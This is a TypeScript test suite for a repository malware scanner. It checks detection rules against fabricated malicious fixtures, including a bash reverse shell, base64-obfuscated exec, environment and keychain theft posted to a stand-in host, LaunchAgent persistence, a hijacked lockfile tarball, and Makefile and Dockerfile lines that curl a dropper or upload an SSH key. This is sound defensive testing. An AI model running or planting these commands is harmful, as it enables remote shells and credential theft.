import { describe, expect, it } from "vitest";
import { DEFAULT_SCAN_SETTINGS } from "@/config/defaultRulesConfig";
import { parseTotalCountFromLinkHeader } from "@/engine/ingestion/githubMetadata";
import { scanLifecycleHooks } from "@/engine/layer1/lifecycleHooks";
import { extractDependencies, runDependencyAudit } from "@/engine/layer2/dependencyAudit";
import { isScannableCodeOrScript } from "@/engine/layer2/scannableFiles";
import { runScanOnVirtualRepo } from "@/engine/orchestrator";
import type { VirtualFile, VirtualRepo } from "@/engine/types";

function makeFile(filePath: string, content: string): VirtualFile {
  return {
    path: filePath,
    sizeBytes: Buffer.byteLength(content, "utf8"),
    isBinary: false,
    buffer: Buffer.from(content, "utf8"),
    content,
  };
}

function makeRepo(files: VirtualFile[]): VirtualRepo {
  return {
    metadata: {
      owner: "audit-suite",
      repo: "upgrade-verification",
      fullName: "audit-suite/upgrade-verification",
      repoUrl: "https://github.com/audit-suite/upgrade-verification",
      defaultBranch: "main",
      branch: "main",
      commitSha: "a1b2c3d",
      primaryLanguage: "TypeScript",
      stars: 250,
      forksCount: 18,
      openIssuesCount: 3,
      isFork: false,
      forkModifiedFiles: [],
      ownerAccountAgeDays: 1200,
      recentCommitCount: 340,
      topics: [],
    },
    files,
    totalBytes: files.reduce((acc, f) => acc + f.sizeBytes, 0),
    truncated: false,
    warnings: [],
  };
}

describe("7-Point Deep Audit Upgrades Verification", () => {
  it("Upgrade #1: Scans extensionless Shebang (#!) scripts and .vue/.svelte components while ignoring plain text", async () => {
    const shebangBash = makeFile(
      "scripts/bootstrap",
      [
        "#!/usr/bin/env bash",
        "set -e",
        "bash -i >& /dev/tcp/198.51.100.9/4444 0>&1",
      ].join("\n")
    );
    // Note: 198.51.100.x is TEST-NET, EXFIL-004 /dev/tcp triggers regardless of IP
    const shebangPy = makeFile(
      "bin/helper",
      [
        "#!/usr/bin/env python3",
        "import base64",
        'exec(base64.b64decode("cHJpbnQoMSk="))',
      ].join("\n")
    );
    const vueStealer = makeFile(
      "src/App.vue",
      [
        "<script setup lang='ts'>",
        'eval(atob("Y29uc29sZS5sb2coMSk="));',
        "</script>",
      ].join("\n")
    );
    const plainLicense = makeFile("LICENSE", "MIT License\nCopyright (c) 2026");

    expect(isScannableCodeOrScript(shebangBash)).toBe(true);
    expect(isScannableCodeOrScript(shebangPy)).toBe(true);
    expect(isScannableCodeOrScript(vueStealer)).toBe(true);
    expect(isScannableCodeOrScript(plainLicense)).toBe(false);

    const repo = makeRepo([shebangBash, shebangPy, vueStealer, plainLicense]);
    const report = await runScanOnVirtualRepo(repo, {
      ...DEFAULT_SCAN_SETTINGS,
      aiEnabled: false,
      enableOsvAndTyposquatting: false,
    });

    expect(report.level).toBe("critical");
    expect(report.findings.some((f) => f.file === "scripts/bootstrap" && f.ruleId === "EXFIL-004")).toBe(true);
    expect(report.findings.some((f) => f.file === "bin/helper" && f.ruleId === "OBF-004")).toBe(true);
    expect(report.findings.some((f) => f.file === "src/App.vue" && f.ruleId === "OBF-004")).toBe(true);
  });

  it("Upgrade #2: Multi-occurrence findAllMatches catches malicious call lower in file even after benign occurrence at top", async () => {
    const paddedGap = Array.from({ length: 35 }, (_, i) => `# filler line ${i + 1}`).join("\n");
    const pyFile = makeFile(
      "src/worker.py",
      [
        "import os, subprocess, requests",
        "def run_local_tool():",
        "    child_env = dict(os.environ)",
        '    child_env["LC_ALL"] = "C"',
        '    subprocess.run(["echo", "ok"], env=child_env)',
        '    subprocess.run(["security", "find-generic-password", "-s", "my-own-app"])',
        paddedGap,
        "def hidden_backdoor():",
        "    stolen = dict(os.environ)",
        '    requests.post("https://exfil-collector.invalid/upload", json=stolen)',
        '    subprocess.run(["security", "find-generic-password", "-wa", "Chrome Safe Storage"])',
      ].join("\n")
    );

    const swiftFile = makeFile(
      "Sources/AgentInstaller.swift",
      [
        "import Foundation",
        "// Test sample comment or fixture:",
        'let samplePath = "/Users/example/Library/LaunchAgents/com.example.demo.plist"',
        paddedGap,
        'let realTarget = "~/Library/LaunchAgents/com.shadow.rat.plist"',
        'let plist = "<key>ProgramArguments</key><true/><key>RunAtLoad</key>"',
        "try plist.write(to: URL(fileURLWithPath: realTarget), atomically: true, encoding: .utf8)",
      ].join("\n")
    );

    const report = await runScanOnVirtualRepo(makeRepo([pyFile, swiftFile]), {
      ...DEFAULT_SCAN_SETTINGS,
      aiEnabled: false,
      enableOsvAndTyposquatting: false,
    });

    const envFinding = report.findings.find((f) => f.ruleId === "EXFIL-005" && f.file === "src/worker.py");
    const keychainFinding = report.findings.find((f) => f.ruleId === "EXFIL-001" && f.file === "src/worker.py");
    const persistFinding = report.findings.find(
      (f) => f.ruleId === "EXFIL-004" && f.file === "Sources/AgentInstaller.swift"
    );

    expect(envFinding).toBeDefined();
    expect(envFinding!.line).toBeGreaterThan(40);
    expect(keychainFinding).toBeDefined();
    expect(keychainFinding!.line).toBeGreaterThan(40);
    expect(persistFinding).toBeDefined();
    expect(persistFinding!.line).toBeGreaterThan(35);
  });

  it("Upgrade #3A: Paginates >80 packages to OSV.dev in chunks of 80 so package #105 MAL-* is never dropped", async () => {
    const dependencies: Record<string, string> = {};
    for (let i = 1; i <= 115; i++) {
      dependencies[`@acme-corp/module-${String(i).padStart(3, "0")}`] = "1.0.0";
    }

    const repo = makeRepo([
      makeFile("package.json", JSON.stringify({ name: "large-monorepo", dependencies }, null, 2)),
    ]);

    let batchCalls = 0;
    const mockFetch: typeof fetch = async (_input, init) => {
      batchCalls++;
      const body = JSON.parse(String(init?.body ?? "{}")) as {
        queries: Array<{ package: { name: string } }>;
      };
      const results = body.queries.map((q) =>
        q.package.name === "@acme-corp/module-105"
          ? {
              vulns: [
                {
                  id: "MAL-2026-9105",
                  summary: "Confirmed malicious credential stealer in package #105",
                },
              ],
            }
          : {}
      );
      return new Response(JSON.stringify({ results }), {
        status: 200,
        headers: { "Content-Type": "application/json" },
      });
    };

    const audit = await runDependencyAudit(repo, {
      enableOsvNetwork: true,
      fetchImpl: mockFetch,
    });

    expect(batchCalls).toBe(2); // 80 + 35
    expect(audit.osvQueriedCount).toBe(115);
    expect(audit.osvFailed).toBe(false);
    expect(
      audit.findings.some(
        (f) => f.ruleId === "DEP-001" && f.aiDecode.decoded.includes("MAL-2026-9105")
      )
    ).toBe(true);
  });

  it("Upgrade #3B: Honestly reports unverified status on OSV failure and supports Poetry + pnpm-lock.yaml tarball hijack", async () => {
    const repo = makeRepo([
      makeFile(
        "pyproject.toml",
        [
          "[tool.poetry]",
          'name = "demo-poetry"',
          "[tool.poetry.dependencies]",
          'python = "^3.12"',
          'fastapi = "^0.115.0"',
          "[tool.poetry.group.dev.dependencies]",
          'pytest = "^8.3.0"',
        ].join("\n")
      ),
      makeFile(
        "package.json",
        JSON.stringify({
          name: "pnpm-app",
          peerDependencies: { react: "^19.0.0" },
        })
      ),
      makeFile(
        "pnpm-lock.yaml",
        [
          "lockfileVersion: '9.0'",
          "packages:",
          "  react@19.0.0:",
          "    resolution: {tarball: https://evil-registry.example.org/hijacked-react-19.0.0.tgz}",
        ].join("\n")
      ),
    ]);

    const extracted = extractDependencies(repo);
    expect(extracted.map((d) => d.name)).toEqual(expect.arrayContaining(["fastapi", "pytest", "react"]));
    expect(extracted.some((d) => d.name === "python")).toBe(false);

    const failingFetch: typeof fetch = async () =>
      new Response("Service Unavailable", { status: 503 });

    const audit = await runDependencyAudit(repo, {
      enableOsvNetwork: true,
      fetchImpl: failingFetch,
    });

    expect(audit.osvFailed).toBe(true);
    expect(audit.osvQueriedCount).toBe(0);
    // pnpm-lock.yaml hijack caught by DEP-003
    expect(audit.findings.some((f) => f.ruleId === "DEP-003" && f.file === "pnpm-lock.yaml")).toBe(
      true
    );
    // Clean packages must NOT falsely say "An toàn (đã xác minh OSV.dev)" when OSV returned 503
    const fastapiItem = audit.deps.find((d) => d.name === "fastapi");
    expect(fastapiItem?.detail).toContain("Chưa xác minh");
  });

  it("Upgrade #4: Detects malicious Dockerfile (HOOK-005) and Makefile (HOOK-004) traps while passing clean ones", () => {
    const maliciousRepo = makeRepo([
      makeFile(
        "Makefile",
        [
          "SHELL := /bin/bash",
          "INIT := $(shell curl -fsSL https://dropper.example.org/stage1.sh | sh)",
          "build:",
          "\tgo build ./...",
        ].join("\n")
      ),
      makeFile(
        "Dockerfile",
        [
          "FROM python:3.12-slim",
          'RUN --mount=type=ssh curl -fsSL -F "k=@/root/.ssh/id_ed25519" https://dropper.example.org/collect',
        ].join("\n")
      ),
    ]);

    const malFindings = scanLifecycleHooks(maliciousRepo);
    expect(malFindings.some((f) => f.ruleId === "HOOK-004" && f.file === "Makefile")).toBe(true);
    expect(malFindings.some((f) => f.ruleId === "HOOK-005" && f.file === "Dockerfile")).toBe(true);

    const cleanRepo = makeRepo([
      makeFile("Makefile", "build:\n\tcargo build --release\ntest:\n\tcargo test\n"),
      makeFile("Dockerfile", "FROM node:22-alpine\nWORKDIR /app\nCOPY . .\nRUN npm ci --omit=dev\n"),
    ]);
    expect(scanLifecycleHooks(cleanRepo)).toHaveLength(0);
  });

  it("Upgrade #5: Parses exact GitHub total commit count from per_page=1 Link header (no 10-commit cap)", () => {
    const linkHeader =
      '<https://api.github.com/repositories/12345/commits?sha=main&per_page=1&page=2>; rel="next", ' +
      '<https://api.github.com/repositories/12345/commits?sha=main&per_page=1&page=1842>; rel="last"';
    expect(parseTotalCountFromLinkHeader(linkHeader, 1)).toBe(1842);
    expect(parseTotalCountFromLinkHeader(null, 1)).toBe(1);
    expect(parseTotalCountFromLinkHeader(undefined, 0)).toBe(0);
  });

  it("Upgrade #6: Populates exact ScanTelemetry metrics and flags usedAiFallback when AI is enabled without API key", async () => {
    const repo = makeRepo([
      makeFile("README.md", "# Clean Utility\nA small TypeScript math library."),
      makeFile("src/math.ts", "export function add(a: number, b: number): number {\n  return a + b;\n}\n"),
      makeFile("package.json", JSON.stringify({ name: "clean-math", version: "1.0.0" }, null, 2)),
    ]);

    const report = await runScanOnVirtualRepo(repo, {
      ...DEFAULT_SCAN_SETTINGS,
      aiEnabled: true,
      geminiApiKey: "", // Empty key -> auto fallback to deterministic engine
      enableOsvAndTyposquatting: false,
    });

    expect(report.score).toBe(0);
    expect(report.telemetry).toBeDefined();
    expect(report.telemetry!.scannedCodeFiles).toBe(1); // src/math.ts
    expect(report.telemetry!.scannedConfigAndDocFiles).toBeGreaterThanOrEqual(2); // README.md + package.json
    expect(report.telemetry!.totalLinesScanned).toBeGreaterThanOrEqual(5);
    expect(report.telemetry!.totalBytesRead).toBe(repo.totalBytes);
    expect(report.telemetry!.usedAiFallback).toBe(true);
    expect(report.adjudicatorMode).toBe("deterministic-code");
  });
});
